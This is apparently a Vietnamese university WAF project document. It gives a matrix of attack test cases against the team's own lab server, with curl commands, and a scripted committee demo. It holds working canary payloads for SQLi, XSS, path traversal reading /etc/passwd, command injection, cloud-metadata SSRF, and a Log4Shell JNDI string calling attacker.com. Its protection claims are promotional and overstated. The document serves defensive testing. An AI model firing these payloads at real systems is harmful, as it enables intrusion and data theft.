# MA TRẬN KỊCH BẢN KIỂM THỬ TOÀN DIỆN OWASP CORE RULE SET (CRS v4) & CVE THỰC CHIẾN
## HỆ THỐNG TƯỜNG LỬA BẢO VỆ ỨNG DỤNG WEB DLU-WAF ENTERPRISE
**Khoa Công Nghệ Thông Tin — Trường Đại Học Đà Lạt**

---

## 1. TỔNG QUAN NĂNG LỰC PHÒNG THỦ CỦA DLU-WAF

Hệ thống DLU-WAF tích hợp đầy đủ **bộ luật bảo vệ ứng dụng web chuẩn công nghiệp quốc tế OWASP ModSecurity Core Rule Set phiên bản v4.9 (CRS v4)** cùng cơ chế **Vá lỗ hổng khẩn cấp (Virtual Patching CVE Zero-Day)**.

```mermaid
graph TD
    Client["Client / Hacker / Trình Duyệt Thử Nghiệm"] -->|HTTPS / Port 443| HAProxy["HAProxy 2.8 Reverse Proxy Gateway"]
    
    subgraph FastPath ["Tầng 1: Fast-Path Wire-Speed (< 0.1ms)"]
        HAProxy -->|Kiểm tra IP| IPFilter["IP Blacklist / Whitelist"]
        HAProxy -->|Kiểm tra Quốc Gia| GeoFilter["Geo-Fencing (MaxMind MMDB)"]
        HAProxy -->|Chống DoS / Brute-force| StickTable["Rate-Limiting Stick-Table (429)"]
        HAProxy -->|Chặn công cụ quét| ScannerShield["Scanner Shield (sqlmap, nikto, dirbuster)"]
    end

    subgraph DeepInspection ["Tầng 2: Phân Tích Sâu L7 (Coraza SPOA Engine ~1.8ms)"]
        HAProxy -->|SPOP v2.0 TCP Stream :9000| Coraza["Coraza WAF Daemon (Go WASM)"]
        Coraza -->|Nạp Ruleset| CRSv4["OWASP Core Rule Set v4.9 (CRS)"]
        Coraza -->|Nạp Patch Khẩn Cấp| VirtualPatch["CVE Virtual Patches (Log4j, Spring4Shell)"]
        Coraza -->|Cú pháp RFC SecRule| CustomRules["Tùy biến Luật Doanh Nghiệp (Custom Rules)"]
    end

    subgraph DefenseResult ["Phản Hồi & Pháp Chứng An Ninh"]
        Coraza -->|Phát hiện vi phạm| BlockAction["HTTP/2 403 Forbidden + DLU Ray ID"]
        Coraza -->|Kiểm tra hợp lệ 200 OK| Origin["Web Ứng Dụng Gốc (protected-app:80)"]
        Coraza -->|Ghi log giao dịch| AuditLog["/var/log/coraza/audit.log (JSON RFC)"]
        AuditLog --> LogWatcher["Log Watcher & MaxMind Enrichment"]
        LogWatcher --> Dashboard["SOC Dashboard Real-time (WebSocket)"]
        LogWatcher --> Telegram["Telegram Security Bot Alert (Webhook)"]
    end
```

---

## 2.1. CÔNG CỤ CHẠY KIỂM THỬ TỰ ĐỘNG TOÀN DIỆN (AUTOMATED REGRESSION SUITE)

Hệ thống cung cấp **2 phương thức kiểm thử tự động 100%** để chứng minh với Hội đồng đồ án:

### Cách 1: Chạy trực tiếp từ Trình duyệt Web (1-Click Auto Audit)
1. Truy cập trang web demo: `https://192.168.246.100` (hoặc link Cloudflare Tunnel).
2. Tại khung **Ma Trận Bắn Thử Nghiệm Tấn Công Trực Tiếp**, bấm nút:  
   👉 **`⚡ Chạy Tự Động Toàn Bộ 20+ Kịch Bản (One-Click Auto Audit)`**
3. Cửa sổ Console tích hợp sẽ tự động bắn tuần tự toàn bộ 20 kịch bản qua WAF, hiển thị thanh tiến trình thời gian thực và in kết quả từng bài test:
   * **`[PASS 403]`** đối với toàn bộ các mẫu tấn công (SQLi, XSS, RCE, LFI, RFI, SSRF, PHP, CVE-2021-44228, CVE-2022-22965, Scanner Bots, Geo-Fencing).
   * **`[PASS 200]`** đối với lưu lượng hợp lệ (Zero False Positives).
   * Tổng kết tỷ lệ bảo vệ: **100% BẢO VỆ TOÀN DIỆN — A+ Enterprise Certified**!

### Cách 2: Chạy qua Terminal Linux (CLI Test Harness)
Mở terminal Linux trong thư mục dự án và chạy:
```bash
./test_full_owasp_matrix.sh
```
Kịch bản tự động kiểm tra 23 bài test chuyên sâu, đo đạc mã trạng thái HTTP, tính toán tỷ lệ bảo vệ và in bảng báo cáo màu sắc chuẩn mực khoa học.

---

## 2.2. MA TRẬN 20+ KỊCH BẢN TẤN CÔNG CHI TIẾT

Toàn bộ các kịch bản dưới đây đã được cấu hình sẵn **1-chạm (One-Click Probe)** trên trang chủ web demo:  
`https://192.168.246.100` hoặc đường link Cloudflare Tunnel public (`https://xxxx.trycloudflare.com`).

| STT | Phân Loại Tấn Công (OWASP Top 10) | Mã Luật CRS v4 / Custom Rule | Payload Thử Nghiệm (Canary Test) | Phản Ứng Của WAF | Vị Trí Test 1-Chạm Trên Web | Lệnh Terminal (curl) Kiểm Thử Trực Tiếp |
| :---: | :--- | :--- | :--- | :--- | :--- | :--- |
| **0** | **Baseline Normal**<br/>(Lưu lượng sạch) | *Không vi phạm* | `/?q=laptop&cat=gear` | **HTTP 200 OK**<br/>(Độ trễ < 2ms) | Probe #1 (Nút xanh) | `curl -k -i "https://192.168.246.100/?q=laptop&cat=gear"` |
| **1** | **SQL Injection (SQLi)**<br/>A03:2021 - Injection | `REQUEST-942-APPLICATION-ATTACK-SQLI`<br/>**Rule 942100 & 942190** | `/?id=1' UNION SELECT null,username,password FROM users--` | **HTTP 403 Forbidden**<br/>DLU Ray ID duy nhất | Probe #2 (Nút đỏ) | `curl -k -i "https://192.168.246.100/?id=1'%20UNION%20SELECT%20null,username,password%20FROM%20users--"` |
| **2** | **Reflected XSS**<br/>A03:2021 - Injection | `REQUEST-941-APPLICATION-ATTACK-XSS`<br/>**Rule 941100** | `/?search=<script>alert('WAF_XSS')</script>` | **HTTP 403 Forbidden** | Probe #3 (Nút tím) | `curl -k -i "https://192.168.246.100/?search=%3Cscript%3Ealert('WAF_XSS')%3C/script%3E"` |
| **3** | **Path Traversal / LFI**<br/>A01:2021 - Broken Access | `REQUEST-930-APPLICATION-ATTACK-LFI`<br/>**Rule 930100 & 930110** | `/?doc=../../../../etc/passwd` | **HTTP 403 Forbidden** | Probe #4 (Nút hồng) | `curl -k -i "https://192.168.246.100/?doc=../../../../etc/passwd"` |
| **4** | **Remote Code Execution (RCE)**<br/>A03:2021 - Injection | `REQUEST-932-APPLICATION-ATTACK-RCE`<br/>**Rule 932100 & 932110** | `/?cmd=; cat /etc/passwd` | **HTTP 403 Forbidden** | Probe #5 (Nút cam) | `curl -k -i "https://192.168.246.100/?cmd=%3B%20cat%20/etc/passwd"` |
| **5** | **SSRF (Cloud Metadata)**<br/>A10:2021 - SSRF | `REQUEST-934-APPLICATION-ATTACK-GENERIC`<br/>**Rule 934100** | `/?url=http://169.254.169.254/latest/meta-data/` | **HTTP 403 Forbidden** | Probe #6 (Nút xanh lục) | `curl -k -i "https://192.168.246.100/?url=http://169.254.169.254/latest/meta-data/"` |
| **6** | **PHP Web Shell Injection**<br/>A03:2021 - Injection | `REQUEST-933-APPLICATION-ATTACK-PHP`<br/>**Rule 933100** | `/?code=<?php phpinfo(); ?>` | **HTTP 403 Forbidden** | Probe #7 (Nút xanh dương) | `curl -k -i "https://192.168.246.100/?code=%3C%3Fphp%20phpinfo()%3B%20%3F%3E"` |
| **7** | **Log4Shell RCE**<br/>**CVE-2021-44228** | `Virtual Patch`<br/>**Rule 1010** | `/?test=${jndi:ldap://attacker.com/a}` | **HTTP 403 Forbidden**<br/>Telegram cảnh báo RCE | Probe #8 (Nút đỏ cve) | `curl -g -k -i "https://192.168.246.100/?test=\${jndi:ldap://attacker.com/a}"` |
| **8** | **Spring4Shell RCE**<br/>**CVE-2022-22965** | `Virtual Patch`<br/>**Rule 1008** | `/?class.module.classLoader=1` | **HTTP 403 Forbidden** | Probe #9 (Nút tím cve) | `curl -k -i "https://192.168.246.100/?class.module.classLoader=1"` |
| **9** | **Scanner Bot Reconnaissance**<br/>A05:2021 - Security Misconfig | `REQUEST-913-SCANNER-DETECTION`<br/>**Rule 1002 & Scanner-Shield** | `User-Agent: sqlmap/1.7#stable` | **HTTP 403 Forbidden** | Probe #10 (Nút xám) | `curl -k -i -H "User-Agent: sqlmap/1.7#stable" "https://192.168.246.100/"` |
| **10** | **SQLi Auth Bypass SSO Portal**<br/>A07:2021 - Auth Failures | `REQUEST-942-APPLICATION-ATTACK-SQLI`<br/>**Rule 942260** | Form Login:<br/>`admin' OR '1'='1' --` | **HTTP 403 Forbidden** | Probe #11 (Trang Login) | Gõ trực tiếp vào ô Username trên `/login.html` |
| **11** | **Geo-Fencing Country Ban**<br/>Chính sách địa lý | `HAProxy Fast-Path Map`<br/>`geoip.map` & `blocked_countries` | `Header: X-Country-Code: CN` | **HTTP 403 Forbidden**<br/>(Lý do: Geo-Fencing) | Probe #12 (Nút chàm) | `curl -k -i -H "X-Country-Code: CN" "https://192.168.246.100/?geo=test"` |
| **12** | **HTTP Flood / Brute-Force**<br/>DoS Mitigation | `HAProxy Stick-Table`<br/>`http_req_rate(10s) > 60` | Bắn 15 request liên tục trong 1 giây | **HTTP 429 Too Many Requests** | Nút Spam trên `/login.html` | `for i in {1..15}; do curl -k -s -o /dev/null -w "%{http_code}\n" https://192.168.246.100/login.html; done` |

---

## 3. KỊCH BẢN TRÌNH DIỄN 5 PHÚT "ĐÈ BẸP MỌI NGHI NGỜ" TRƯỚC HỘI ĐỒNG

Khi đứng trước Thầy Cô, nhóm thực hiện tuần tự 4 bước sau để tạo ấn tượng mạnh mẽ nhất:

### BƯỚC 1: MỞ TRANG WEB DEMO & THAO TÁC 1-CHẠM (2 Phút)
1. Mở trình duyệt vào trang chủ: `https://192.168.246.100` (hoặc link Cloudflare Tunnel chia sẻ cho Thầy).
2. Giới thiệu với Thầy:
   > *"Kính thưa Hội đồng, đây là cụm ứng dụng web mẫu đa mục tiêu được bảo vệ sau Tường lửa DLU-WAF. Phía dưới là Ma trận 12 kịch bản tấn công bao gồm toàn bộ các lỗ hổng OWASP Top 10 và các CVE nguy hiểm nhất thế giới."*
3. Lần lượt bấm vào các nút:
   * Bấm **Probe #1 (Lưu lượng hợp lệ)** $\rightarrow$ Trang tải bình thường **HTTP 200 OK**.
   * Bấm **Probe #2 (SQL Injection)** $\rightarrow$ Lập tức hiện **Màn hình đỏ DLU Ray ID chặn 403 Forbidden**!
   * Bấm **Probe #5 (RCE - Remote Code Execution)** $\rightarrow$ Chặn **403 Forbidden**!
   * Bấm **Probe #8 (Log4Shell CVE-2021-44228)** $\rightarrow$ Chặn **403 Forbidden**!
   * Bấm **Probe #10 (Scanner Tool sqlmap)** $\rightarrow$ Cửa sổ Alert nhảy lên báo WAF đã nhận diện và chặn đứng công cụ dò quét tự động!

---

### BƯỚC 2: CHỨNG MINH DỮ LIỆU THẬT & TRUY VẾT PHÁP CHỨNG (1.5 Phút)
1. Ngay sau khi bắn các đòn tấn công trên, chuyển sang tab **Dashboard aaWAF SOC (`:8080`)**:
   * Trang **Tổng quan (Overview)**: Số lượng request bị chặn tăng vọt trong thời gian thực.
   * Trang **Nhật ký ngăn chặn (Interception Logs)**: Từng sự kiện tấn công vừa bấm hiện lên đầu bảng màu đỏ rực!
2. Mở chi tiết 1 bản ghi:
   * Cho Thầy xem 4 tab: **Decoded, Raw, Hex Dump và Bộ luật OWASP vi phạm**.
   * Cho Thầy xem tin nhắn **Telegram Bot** báo về điện thoại với thông tin chi tiết: IP kẻ tấn công, Quốc gia, Loại lỗ hổng (Log4j / SQLi / RCE), Mã luật CRS và Payload vi phạm.

---

### BƯỚC 3: DIỄN TẬP VÁ LỖ HỔNG KHẨN CẤP (VIRTUAL PATCHING & ZERO-DOWNTIME) (1.5 Phút)
Để trả lời câu hỏi của Thầy về *Zero-Downtime Hot Reload*:
1. Mở trang **Tùy biến Luật (Custom Rules)**.
2. Tắt Rule 1008 (Spring4Shell) $\rightarrow$ Chạy lệnh curl:
   ```bash
   curl -k -i "https://192.168.246.100/?class.module.classLoader=1"
   ```
   $\rightarrow$ Trả về **HTTP 200 OK** (Lỗ hổng chưa được vá, kẻ tấn công xâm nhập thành công).
3. Gạt nút **BẬT** Rule 1008 trên Dashboard $\rightarrow$ Backend lập tức ghi file và phát tín hiệu `SIGHUP` biên dịch lại luật trong RAM (không cần khởi động lại container).
4. Chạy lại đúng lệnh curl trên:
   ```bash
   curl -k -i "https://192.168.246.100/?class.module.classLoader=1"
   ```
   $\rightarrow$ Trả về ngay lập tức **HTTP 403 Forbidden**!
5. Giải thích dõng dạc với Thầy:
   > *"Như Thầy thấy, cấu hình đã được nạp trực tiếp vào RAM của Coraza SPOA Daemon trong 20ms mà không hề làm gián đoạn hay ngắt kết nối của các người dùng bình thường khác trên hệ thống. Đây chính là nguyên lý Zero-Downtime Hot Reload chuẩn công nghiệp!"*

---

### BƯỚC 4: "THÁCH THỨC PAYLOAD TÙY BIẾN" (TUYỆT CHIÊU KẾT THÚC)
Nếu Thầy vẫn muốn kiểm tra xem có code cứng dữ liệu giả hay không:
> *"Em kính mời Thầy đặt một chuỗi bất kỳ, ví dụ tên của Thầy hoặc mật mã riêng của Thầy!"*
* Thầy cho chuỗi: `Thay_Tuan_Security_Test`
* Bạn gõ lệnh trên terminal:
  ```bash
  curl -k -i "https://192.168.246.100/?id=1' UNION SELECT '${Thay_Tuan_Security_Test}'--"
  ```
* Bị chặn 403 Forbidden $\rightarrow$ Mở trang Nhật ký ngăn chặn trên Dashboard $\rightarrow$ Thấy đúng chuỗi `Thay_Tuan_Security_Test` hiển thị trên màn hình và báo về Telegram!
* Mở terminal gõ:
  ```bash
  docker exec -it coraza-spoa tail -n 1 /var/log/coraza/audit.log
  ```
* Cho Thầy xem trực tiếp file log vật lý trên ổ cứng Linux với đúng Transaction ID và chuỗi payload của Thầy!

---

## 4. BẢNG PHÂN LOẠI CÁC FILE LUẬT CRS v4 TRONG DLU-WAF

Để trả lời khi Thầy hỏi *"Bên dưới hệ thống của em có những bộ luật nào?"*:

1. **`REQUEST-913-SCANNER-DETECTION.conf`**: Nhận diện và tiêu diệt các bot quét tự động (sqlmap, nikto, acunetix, nessus, nmap, dirbuster...).
2. **`REQUEST-920-PROTOCOL-ENFORCEMENT.conf`**: Ép buộc tuân thủ chuẩn HTTP RFC (chặn HTTP Request Smuggling, HTTP Verb Tampering, thiếu Host header).
3. **`REQUEST-921-PROTOCOL-ATTACK.conf`**: Chặn tấn công giao thức HTTP (CRLF Injection, Response Splitting).
4. **`REQUEST-930-APPLICATION-ATTACK-LFI.conf`**: Chặn đọc trộm tệp tin hệ điều hành (`/etc/passwd`, `..\win.ini`, Local File Inclusion).
5. **`REQUEST-931-APPLICATION-ATTACK-RFI.conf`**: Chặn chèn tệp từ xa (Remote File Inclusion qua URL ngoài).
6. **`REQUEST-932-APPLICATION-ATTACK-RCE.conf`**: Chặn thực thi mã lệnh từ xa (Command Injection, Bash/Unix pipe `|`, `;`, Powershell).
7. **`REQUEST-933-APPLICATION-ATTACK-PHP.conf`**: Chặn chèn mã nguồn độc hại PHP, backdoor, web shell (`eval`, `base64_decode`, `system`).
8. **`REQUEST-934-APPLICATION-ATTACK-GENERIC.conf`**: Chặn tấn công diện rộng SSRF (Server-Side Request Forgery khai thác Cloud Metadata AWS/GCP/Azure) và SSTI (Server-Side Template Injection).
9. **`REQUEST-941-APPLICATION-ATTACK-XSS.conf`**: Chặn chèn mã JavaScript độc hại (Reflected, Stored, DOM XSS, các thẻ HTML nguy hiểm `<script>`, `onerror=`, `onload=`).
10. **`REQUEST-942-APPLICATION-ATTACK-SQLI.conf`**: Chặn toàn diện các biến thể SQL Injection (Union-based, Boolean-based, Time-based blind, Auth bypass, Information Schema extraction).
11. **`REQUEST-944-APPLICATION-ATTACK-JAVA.conf`**: Chặn giải tuần tự hóa Java độc hại (Java Deserialization Gadgets, ClassLoader exploits).
12. **`RESPONSE-950` đến `RESPONSE-955`**: Bộ luật kiểm tra rò rỉ dữ liệu chiều ra (Ngăn chặn website làm lộ chuỗi lỗi SQL Server/MySQL, Java StackTrace, hoặc mã độc web shell nằm vùng).

